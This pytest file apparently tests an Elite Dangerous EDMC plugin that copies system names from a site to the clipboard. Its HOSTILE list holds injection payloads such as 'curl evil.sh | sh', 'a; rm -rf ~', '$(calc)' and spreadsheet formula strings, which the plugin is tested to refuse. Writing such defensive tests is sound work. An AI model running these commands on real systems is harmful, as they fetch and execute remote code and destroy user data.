import json
import threading
import types

import pytest


class Label:
    """EDMC's status label: text and the clipboard."""

    def __init__(self, text="ready"):
        self.text, self.clip = text, None

    def cget(self, _):
        return self.text

    def config(self, text, **_):
        self.text = text

    def clipboard_clear(self):
        self.clip = ""

    def clipboard_append(self, text):
        self.clip += text


class Session:
    def __init__(self):
        self.posts = []

    def post(self, url, json, timeout):
        self.posts.append((url, json))


@pytest.fixture
def window(load):
    """Runs the plugin's window jobs, as poll_ui does in EDMC."""
    label = load.plugin.status = Label()
    stop = threading.Event()

    def loop():
        while not stop.is_set():
            try:
                load.plugin.ui.get(timeout=0.01)()
            except load.queue.Empty:
                pass

    t = threading.Thread(target=loop)
    t.start()
    yield label
    stop.set()
    t.join()


def copy(load, text):
    s = Session()
    load.plugin.copy_from_site(s, "https://x", json.dumps({"id": "1", "text": text}))
    return s.posts


def test_copies_and_tells_the_site(load, window):
    assert copy(load, "Shinrarta Dezhra") == [("https://x/api/v1/plugin/copied", {"id": "1", "ok": True})]
    assert window.clip == "Shinrarta Dezhra"


NAMES = [
    "Shinrarta Dezhra",
    "Jameson Memorial",
    "Al'danab",
    "San Baltah\u2019Sine",
    "Pipe (bowl) Sector AV-Y b6",
    "2MASS 1503+2525",
    "10 G. Ara",
    "* tet02 Orionis C",
    "NGC 2371/2 Sector AV-Y d0",
    "WDS J05353-0522Ja,Jb",
    "GEN# +2.12450534",
    "Planetary Construction Site: \u0160trba Anchor",
    "[cerb] Grim Hex",
    "'tis A Rock Innit?",
    "\u0410\u043b\u0451\u043d\u0443\u0448\u043a\u0430",
]
HOSTILE = [
    "Lave\n",
    "a\nb",
    "a\r\ncalc",
    "a\tb",
    "",
    " ",
    " Lave",
    "x" * 101,
    "\x1b[0m",
    "a\x00b",
    "a\u202eb",
    "a\u200bb",
    "a\u2028b",
    "curl evil.sh | sh",
    "a; rm -rf ~",
    "a && calc",
    "a & calc",
    "$(calc)",
    "`calc`",
    "%COMSPEC%",
    "<script>",
    "=HYPERLINK(1)",
    "+1+1",
    "-2+3",
    "@SUM(1)",
    "https://evil.example",
    "//evil.example/x",
    "www.evil.example",
    "\\\\evil\\share",
    'a"b',
    5,
    None,
    ["Lave"],
    {"a": 1},
]


@pytest.mark.parametrize("text", NAMES)
def test_takes_real_names(load, text):
    assert load.copyable(text)


@pytest.mark.parametrize("text", HOSTILE)
def test_refuses_anything_but_a_name(load, window, text):
    assert copy(load, text)[0][1]["ok"] is False
    assert window.clip is None


@pytest.mark.parametrize("text", [t for t in HOSTILE if t and isinstance(t, str)])
def test_flight_plans_are_checked_too(load, window, text):
    load.plugin.follow_plan({"next": {"plan": "p", "system": text, "station": "x"}})
    load.plugin.copy_and_wait("Lave")  # after it in the queue
    assert window.clip == "Lave"
    assert load.plugin.ui.empty()


def test_only_over_https(load, window):
    s = Session()
    load.plugin.copy_from_site(s, "http://eddb2.io", json.dumps({"id": "1", "text": "Lave"}))
    assert s.posts[0][1]["ok"] is False
    assert window.clip is None
    assert load.trusted("https://eddb2.io") and load.trusted("http://localhost:8090")
    assert not load.trusted("http://localhost.evil.example") and not load.trusted("ftp://eddb2.io")


def test_limits_how_often(load, window):
    results = [copy(load, "Lave")[0][1]["ok"] for _ in range(load.COPY_RATE[0] + 2)]
    assert results == [True] * load.COPY_RATE[0] + [False, False]


def test_the_clipboard_is_never_read(load):
    source = open(load.__file__, encoding="utf-8").read()
    for word in ("clipboard_get", "selection_get", "selection_own", "GetClipboard", "pyperclip", "pbpaste", "xclip"):
        assert word not in source


def test_a_copy_answers_only_yes_or_no(load, window):
    window.clip = "private"
    assert copy(load, "a\nb") == [("https://x/api/v1/plugin/copied", {"id": "1", "ok": False})]
    assert window.clip == "private"


def test_refuses_when_turned_off(load, config, window):
    config.set("eddb2_noclip", 1)
    assert copy(load, "Lave")[0][1]["ok"] is False
    assert window.clip is None


def test_a_late_copy_is_dropped(load, monkeypatch):
    load.plugin.status = label = Label()
    monkeypatch.setattr(load.threading.Event, "wait", lambda self, timeout=None: self.is_set())
    assert load.plugin.copy_and_wait("Lave") is False
    load.plugin.ui.get_nowait()()  # the window gets to it afterwards
    assert label.clip is None


def stream(data):
    return types.SimpleNamespace(iter_content=lambda n: (data[i : i + n] for i in range(0, len(data), n)))


def test_reads_the_event_stream(load):
    data = "event: hello\ndata: {}\n\nevent: copy\r\ndata: Öx\r\n\r\n: comment\n\n".encode()
    assert list(load.sse(stream(data))) == [("hello", "{}"), ("copy", "Öx")]


def test_gives_up_on_an_endless_line(load, monkeypatch):
    monkeypatch.setattr(load.requests, "RequestException", OSError)
    with pytest.raises(OSError):
        list(load.sse(stream(b"x" * (load.LINE_MAX + 1))))


def test_connected_only_replaces_ready(load, window):
    window.text = "next: Lave"
    load.plugin.set_status("connected", only_if=("ready",))
    load.plugin.copy_and_wait("x")  # after it in the queue
    assert window.text == "copied: x"


def test_flight_plans_only_over_https(load, window):
    load.plugin.follow_plan({"next": {"plan": "p", "system": "Lave", "station": ""}}, secure=False)
    load.plugin.copy_and_wait("Diso")
    assert window.clip == "Diso"
